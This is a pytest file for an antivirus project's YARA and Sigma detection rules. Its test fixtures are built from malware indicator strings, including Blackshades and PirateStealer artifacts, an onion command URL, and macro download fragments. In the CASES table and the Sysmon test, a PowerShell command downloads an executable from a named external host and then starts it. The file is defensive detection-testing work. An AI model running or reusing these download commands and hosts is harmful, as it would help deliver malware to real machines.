"""Inert predicate ablations and log controls; no sample bytes or execution."""
import json
from pathlib import Path
import pytest
from aegisav import behavior, runtime_sigma, static_sigma
from aegisav.yara_engine import load_yara_engine
from test_archive2025_candidates import inert, hits

ROOT = Path(__file__).resolve().parents[2]
CASES = {
 'BlackshadesReportArtifacts': (['SPY_NET_RATMUTEX', 'FORM_GRABBER_REPORT',
   'PASSWORDS_REPORT', 'KEYLOGGER_REPORT', '/cmd.php?key='],
   [('MSVBVM60.DLL', ['DllFunctionCall'])]),
 'OnionCommandClient': (['http://pm2pavba27wr4m34.onion/command.txt'],
   [('WS2_32.dll', ['connect', 'recv']), ('ADVAPI32.dll', ['RegSetValueExA']),
    ('KERNEL32.dll', ['WriteFile'])]),
 'BbcctNetworkCleanup': ([r'c:\bbcct.exe', r'c:\filedebug', r'del .\killit.bat > nul',
   'PassWord_Thread'], [('wininet.dll', ['InternetReadFile']), ('shell32.dll', ['ShellExecuteA']),
    ('wsock32.dll', ['connect'])]),
 'UserFormTempStage': (['Attribute VB_Name = "UserForm1"',
   'Set qw = CreateObject("ADODB.Stream")',
   'vbn = Enco(Environ("temp") & UserForm1.Caption, UserForm1.TextBox1.Value)',
   'WinExec Environ("temp") & UserForm1.Caption, SW_HIDE'], []),
 'DatopMacroCampaign': (['URLDownloadT', '"s://d"&"ongarza.com/gJW5ma382Z/x.h"',
   ':\\Datop\\good.good",0,5)', ':\\Datop\\good1.good",0,5)'], []),
 'PirateInjectorArtifacts': ([r'\PirateStealer-main\src\Injector\PirateStealer\obj\Debug\PirateStealer.pdb',
   'PirateMonsterInjector',
   'https://raw.githubusercontent.com/Stanley-GF/PirateStealer/main/src/Injection/injection',
   'https://discord.com/api/webhooks/INERT_NO_TOKEN', 'DownloadString'],
   [('mscoree.dll', ['_CorExeMain'])]),
 'WorkContextPowerShellStage': (['<soapenv:Envelope', 'http://bea.com/2004/06/soap/workarea/',
   'powershell (new-object System.Net.WebClient).DownloadFile(',
   'http://fk.openyourass.club/download.exe', ';start %SystemRoot%/Temp/whdwfkwirutkqzl31995.exe'], []),
 'TelemetryFodhelperStage': ([r'\Microsoft\TelemetryServices', r'\fodhelper.exe',
   r'C:\Windows\System32\schtasks.exe'], [('KERNEL32.dll', ['CopyFileW', 'CreateProcessW']),
    ('SHELL32.dll', ['SHGetFolderPathW'])]),
}

@pytest.fixture(scope='module')
def assets():
    p = ROOT / 'rules/yara/archive2025_candidates'
    return load_yara_engine(p, p/'metadata.json'), static_sigma.load_assets(ROOT/'rules/sigma/archive2025_static')

def fixture(name, markers=None, omit=None, wide=False):
    values, imports = CASES[name]
    values = values if markers is None else markers
    if imports:
        return inert((False, values, imports), omit_import=omit, wide=wide)
    magic = bytes.fromhex('d0cf11e0a1b11ae1') if name=='DatopMacroCampaign' else b'INERT NONEXECUTABLE TEXT'
    return magic + b'\0'*256 + '\0'.join(values).encode('utf-16le' if wide else 'ascii')

def matched(assets, raw):
    y, s = assets
    yh = hits(y, raw)
    sh = {r['feature_set'] for r in static_sigma.analyze(raw, s)['matches']}
    assert yh == sh
    return yh

@pytest.mark.parametrize('name', CASES)
@pytest.mark.parametrize('wide', [False, True])
def test_original_predicates_and_each_missing_literal(assets, name, wide):
    key = 'Archive_Feature_'+name
    values, _ = CASES[name]
    assert matched(assets, fixture(name, wide=wide)) == {key}
    for i in range(len(values)):
        assert key not in matched(assets, fixture(name, values[:i]+values[i+1:], wide=wide))

@pytest.mark.parametrize('name', [n for n, (_, imports) in CASES.items() if imports])
def test_every_import_and_pe_header_are_required(assets, name):
    key = 'Archive_Feature_'+name
    for _, imports in CASES[name][1]:
        for api in imports:
            assert key not in matched(assets, fixture(name, omit=api))
    assert key not in matched(assets, fixture(name).replace(b'MZ', b'ZZ', 1))

def test_ole_header_requires_offset_zero(assets):
    raw = fixture('DatopMacroCampaign')
    assert not matched(assets, b'INERT PREFIX'+raw)
    assert not matched(assets, b'ZZ'+raw[2:])

def test_common_admin_browser_and_macro_components_are_not_sufficient(assets):
    controls = [b'Ordinary SOAP WorkContext http://bea.com/2004/06/soap/workarea/',
                b'Ordinary browser https://discord.com/api/webhooks/ example',
                b'Attribute VB_Name = "UserForm1"\nADODB.Stream\nWinExec',
                b'legitimate Tor client hidden_service::fetch_hidden_service_descriptor()',
                b'C:\\Windows\\System32\\schtasks.exe /query /fo list']
    for raw in controls:
        assert not matched(assets, raw)

@pytest.mark.parametrize('name', ['OnionCommandClient', 'BbcctNetworkCleanup', 'TelemetryFodhelperStage'])
def test_runtime_calls_need_same_process_and_each_call(name):
    rule = next(r for r in runtime_sigma.load_rules(ROOT/'rules/sigma/archive2025_runtime')
                if r['x_aegisav']['paired_static_feature_set']=='Archive_Feature_'+name)
    calls = [{'api': v.strip('|'), 'arguments': {}}
             for v in rule['detection']['selection_apis']['ApiNames|contains|all']]
    def check(groups):
        wire = json.dumps({'schema':'aegisav-runtime-v1', 'processes':[{'calls':g} for g in groups]}).encode()
        return runtime_sigma.analyze(wire, [rule])['matches']
    assert check([calls])
    for i in range(len(calls)):
        assert not check([calls[:i]+calls[i+1:]])
    assert not check([calls[:1], calls[1:]])
    assert rule['x_aegisav']['validation']=='unvalidated_on_real_sample_telemetry'

def test_workcontext_sysmon_requires_java_child_and_campaign_command():
    rule = next(r for r in behavior.load_rules(rule_profile='archive2025_candidates')
                if r.get('x_aegisav', {}).get('paired_static_feature_set')=='Archive_Feature_WorkContextPowerShellStage')
    fields = {'ParentImage':r'C:\Java\java.exe', 'Image':r'C:\Windows\powershell.exe',
              'CommandLine':"powershell DownloadFile('http://fk.openyourass.club/download.exe', '%SystemRoot%/Temp/whdwfkwirutkqzl31995.exe')"}
    assert behavior.evaluate_rule(rule, {'event_id':1, 'fields':fields})['status']=='matched'
    for key in fields:
        changed = {k:v for k,v in fields.items() if k!=key}
        assert behavior.evaluate_rule(rule, {'event_id':1, 'fields':changed})['status']!='matched'
    assert behavior.evaluate_rule(rule, {'event_id':11, 'fields':fields})['status']!='matched'
    assert rule['x_aegisav']['validation']=='unvalidated_on_real_sample_telemetry'
